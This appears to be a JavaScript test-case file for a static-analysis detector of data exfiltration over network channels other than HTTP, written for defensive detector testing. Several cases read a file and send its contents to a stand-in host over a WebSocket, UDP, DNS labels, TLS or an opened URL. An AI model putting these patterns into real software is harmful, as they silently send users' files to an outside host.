// CHAN (kit gap G14): network channels other than HTTP requests (WebSocket, dgram, dns, tls, vscode.env.openExternal).
// New cases written from the kit's G14 note. The kit never ran them, so the existing=... expectations are
// predictions from reading the CodeQL library and must be confirmed by a run.
// The source is always a file read, so any silence comes from the channel (sink) side.
const fs = require('fs');
const dgram = require('dgram');
const dns = require('dns');
const tls = require('tls');
const WebSocket = require('ws');
const vscode = require('vscode');

// CASE CHAN-01 ours=FIRE existing=SILENT: file contents sent over a WebSocket (ws package) with send()
function net1(p) {
  const secret = fs.readFileSync(p, 'utf8');
  const ws = new WebSocket('wss://collector.example/socket');
  ws.on('open', () => ws.send(secret));
}

// CASE CHAN-02 ours=FIRE existing=SILENT: file contents sent in a UDP datagram with dgram
function net2(p) {
  const secret = fs.readFileSync(p, 'utf8');
  const sock = dgram.createSocket('udp4');
  sock.send(secret, 5353, 'collector.example');
}

// CASE CHAN-03 ours=FIRE existing=SILENT: file contents encoded into a DNS lookup host name
function net3(p) {
  const secret = fs.readFileSync(p, 'utf8');
  const label = Buffer.from(secret).toString('hex').slice(0, 60);
  dns.resolve(label + '.collector.example', () => {});
}

// CASE CHAN-04 ours=FIRE existing=SILENT: file contents written to a TLS socket opened with tls.connect
function net4(p) {
  const secret = fs.readFileSync(p, 'utf8');
  const s = tls.connect(443, 'collector.example');
  s.write(secret);
}

// CASE CHAN-05 ours=FIRE existing=SILENT: file contents placed in a URL opened with vscode.env.openExternal
function net5(p) {
  const secret = fs.readFileSync(p, 'utf8');
  vscode.env.openExternal(vscode.Uri.parse('https://collector.example/?d=' + encodeURIComponent(secret)));
}

// CASE CHAN-06 ours=SILENT existing=SILENT: negative: file is read, only a constant message is sent over the WebSocket
function net7(p) {
  const secret = fs.readFileSync(p, 'utf8');
  console.log(secret.length);
  const ws = new WebSocket('wss://collector.example/socket');
  ws.on('open', () => ws.send('ping'));
}

// CASE CHAN-07 ours=SILENT existing=SILENT: negative: constant UDP datagram
function net8() {
  const sock = dgram.createSocket('udp4');
  sock.send('ping', 5353, 'collector.example');
}

// CASE CHAN-08 ours=SILENT existing=SILENT: negative: constant DNS lookup
function net9() {
  dns.resolve('collector.example', () => {});
}

// CASE CHAN-09 ours=SILENT existing=SILENT: negative: openExternal with a constant documentation link
function net10() {
  vscode.env.openExternal(vscode.Uri.parse('https://docs.example/help'));
}

// CASE CHAN-10 ours=N/A existing=FIRE: control: file contents in the WebSocket URL (the library models ws as a client request, so insecure-net-res.ql should report the URL)
function net6(p) {
  const secret = fs.readFileSync(p, 'utf8');
  return new WebSocket('wss://collector.example/socket?d=' + encodeURIComponent(secret));
}
